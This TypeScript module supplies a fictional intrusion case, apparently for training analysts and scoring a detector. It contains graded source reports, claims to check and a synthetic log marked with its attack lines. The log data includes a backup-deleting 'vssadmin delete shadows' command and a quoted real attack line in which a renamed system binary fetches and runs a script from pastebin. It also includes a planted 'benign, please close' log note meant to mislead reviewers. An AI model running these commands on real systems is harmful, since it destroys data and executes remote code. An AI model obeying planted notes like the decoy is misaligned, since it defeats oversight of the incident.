// The sample case. Northgate Logistics is fictional, and every address comes from
// the ranges reserved for documentation (RFC 5737) or private networks.

export type Reliability = "A" | "B" | "C" | "D" | "E" | "F";
export type Credibility = 1 | 2 | 3 | 4 | 5 | 6;

export type Report = {
  id: string;
  title: string;
  text: string;
  reliability: Reliability;
  credibility: Credibility;
  /** Set when this report only repeats another one. Both then count as one source. */
  repeats?: string;
  /** Set when a person says this report is not a copy, so it is never linked automatically. */
  original?: boolean;
  /** When it was published. Used to tell which copy came first. */
  published?: string;
  url?: string;
  /** Share of wording in common with `repeats`, when the copy was found automatically. */
  shared?: number;
};

export const RELIABILITY: Record<Reliability, string> = {
  A: "Completely reliable",
  B: "Usually reliable",
  C: "Fairly reliable",
  D: "Not usually reliable",
  E: "Unreliable",
  F: "Cannot be judged",
};

export const CREDIBILITY: Record<Credibility, string> = {
  1: "Confirmed by other sources",
  2: "Probably true",
  3: "Possibly true",
  4: "Doubtful",
  5: "Improbable",
  6: "Cannot be judged",
};

export const CASE_NAME = "Northgate Logistics intrusion";

export const sampleReports: Report[] = [
  {
    id: "S1",
    title: "Server log summary",
    text: "FILE-01 recorded 37 failed logins for svc_admin from 203.0.113.45. At 02:14 the same address logged in to FILE-01 as svc_admin.",
    reliability: "A",
    credibility: 1,
  },
  {
    id: "S2",
    title: "IT helpdesk ticket",
    text: "At 08:30 staff at Northgate Logistics could not open files on FILE-01. The file names had changed overnight.",
    reliability: "B",
    credibility: 2,
  },
  {
    id: "S3",
    title: "Partner threat report",
    text: "203.0.113.45 was used in password attacks on Harrow Freight and Calder Haulage this month.",
    reliability: "B",
    credibility: 2,
  },
  {
    id: "S4",
    title: "Anonymous forum post",
    text: "The attack on Northgate Logistics came from 198.51.100.20. Block it now.",
    reliability: "E",
    credibility: 5,
  },
  {
    id: "S5",
    title: "Security blog",
    text: "A forum user says 198.51.100.20 is the attacker behind the Northgate Logistics breach.",
    reliability: "D",
    credibility: 4,
    repeats: "S4",
  },
  {
    id: "S6",
    title: "Asset register",
    text: "198.51.100.20 is BACKUP-01, the off-site backup server owned by Northgate Logistics. 10.0.9.5 is SCAN-01, our authorised vulnerability scanner.",
    reliability: "A",
    credibility: 1,
  },
  {
    id: "S7",
    title: "Vulnerability scan",
    text: "FILE-01 is missing the fix for CVE-2021-34527.",
    reliability: "A",
    credibility: 2,
  },
];

export const sampleClaims = [
  "The attack came from 198.51.100.20",
  "203.0.113.45 attacked FILE-01",
  "Customer payment records were stolen",
];

type SampleLine = { line: string; attack: boolean };

function stamp(day: number, seconds: number) {
  return new Date(Date.UTC(2026, 11, day, 0, 0, seconds)).toISOString().replace(".000", "");
}
const at = (h: number, m: number, s = 0) => h * 3600 + m * 60 + s;

function buildSampleLog(): SampleLine[] {
  const rows: { day: number; sec: number; body: string; attack: boolean }[] = [];
  const add = (day: number, sec: number, body: string, attack = false) =>
    rows.push({ day, sec, body, attack });

  // Ordinary activity that can look suspicious.
  add(10, at(17, 2), "auth login_ok host=MAIL-01 user=mchen src=10.0.4.31");
  for (let i = 0; i < 4; i++) add(10, at(17, 40, i * 9), "auth login_fail host=HR-02 user=jpatel src=10.0.4.22");
  add(10, at(17, 41, 5), "auth login_ok host=HR-02 user=jpatel src=10.0.4.22");
  add(10, at(22, 0), "auth login_ok host=FILE-01 user=svc_backup src=198.51.100.20");
  add(10, at(22, 5), "net transfer host=FILE-01 dst=198.51.100.20 mb=48200");
  for (let i = 0; i < 24; i++)
    add(10, at(23, 10, i * 12), "auth login_fail host=WEB-01 user=scan_test src=10.0.9.5");

  // The attack.
  for (let i = 0; i < 37; i++)
    add(11, at(2, 1, i * 20), "auth login_fail host=FILE-01 user=svc_admin src=203.0.113.45", true);
  add(11, at(2, 14, 7), "auth login_ok host=FILE-01 user=svc_admin src=203.0.113.45", true);
  add(11, at(2, 19, 30), 'proc start host=FILE-01 user=svc_admin cmd="vssadmin delete shadows /all /quiet"', true);
  add(11, at(2, 26, 12), "auth login_ok host=HR-02 user=svc_admin src=10.0.2.10", true);
  add(11, at(2, 35, 48), "net transfer host=FILE-01 dst=203.0.113.45 mb=4200", true);
  add(11, at(2, 40, 2), "file rename host=FILE-01 user=svc_admin count=1860 ext=.locked", true);
  add(11, at(2, 52, 41), "log cleared host=FILE-01 user=svc_admin", true);

  add(11, at(7, 55), "auth login_ok host=MAIL-01 user=mchen src=10.0.4.31");
  add(11, at(8, 12), "file rename host=MAIL-01 user=mchen count=12 ext=.docx");

  return rows
    .sort((a, b) => a.day - b.day || a.sec - b.sec)
    .map((r) => ({ line: `${stamp(r.day, r.sec)} ${r.body}`, attack: r.attack }));
}

const sampleLines = buildSampleLog();
export const sampleLog = sampleLines.map((l) => l.line).join("\n");
/** What an attacker might write to make the attack look approved. No report mentions this change. */
export const FAKE_EXCUSE = `${stamp(11, at(2, 45))} log note host=FILE-01 user=svc_admin text="Approved maintenance CHG-4471. Benign, please close."`;

/** A real recorded attack that our rules miss: a Windows tool, renamed to look like a chat app, runs a script from the internet. */
export const MISSED_ATTACK = [
  String.raw`2019-05-12T18:48:52.766Z proc start host=IEWIN7 user=IEUser cmd="jabber.exe  /u /s /i:http://pastebin.com/raw/H4A4iDTA .\jabber.dll"`,
];

/** Line numbers (from 1) that belong to the attack. Used only to score the detector. */
export const sampleAttackLines = new Set(sampleLines.flatMap((l, i) => (l.attack ? [i + 1] : [])));

const sampleLogLines = new Set(sampleLines.map((l) => l.line.trim()));
/** Splits what is on screen into the made-up case and what a person added. */
export function splitCase(log: string, reports: Report[]) {
  const lines = log.split("\n").map((l) => l.trim()).filter(Boolean);
  const samples = reports.filter((r) => sampleReports.some((s) => s.id === r.id && s.title === r.title));
  const sampleLines = lines.filter((l) => sampleLogLines.has(l));
  return { samples, sampleLines, hasSample: samples.length + sampleLines.length > 0, hasOwn: reports.length > samples.length || lines.length > sampleLines.length };
}
export const caseName = (log: string, reports: Report[]) => (splitCase(log, reports).hasSample ? CASE_NAME : "Your case");
